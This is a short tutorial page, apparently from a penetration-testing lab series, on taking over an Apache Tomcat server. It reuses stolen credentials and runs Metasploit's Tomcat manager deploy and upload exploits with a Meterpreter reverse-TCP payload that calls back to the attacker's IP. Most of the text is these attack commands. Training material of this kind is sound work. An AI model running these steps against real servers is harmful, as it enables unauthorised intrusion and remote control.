# Tomcat remote code execution

## Pre requisites
[Elastic search directory traversal](elastic-search-directory-traversal)

## Intro

## Activity



Remote code execution tomcat
----------------------------

services -S tomcat
Go to all these ports in a browser and find out which one is really our tomcat
try using the credentials stolen in the Elastic search tutorial

now we can do remote code execution

search tomcat
use exploit/multi/http/tomcat_mgr_deploy
set target 1 (windows)
set RPORT 8282
set payload windows/meterpreter/reverse_tcp
set LHOST [your ip]

HMM FORBIDDEN - DIDN'T WORK

use exploit/multi/http/tomcat_mgr_upload
set all target, payload and options

exploit

nailed it


## Extensions

[Windows Privelige Escalation](windows-privilige-escalation)

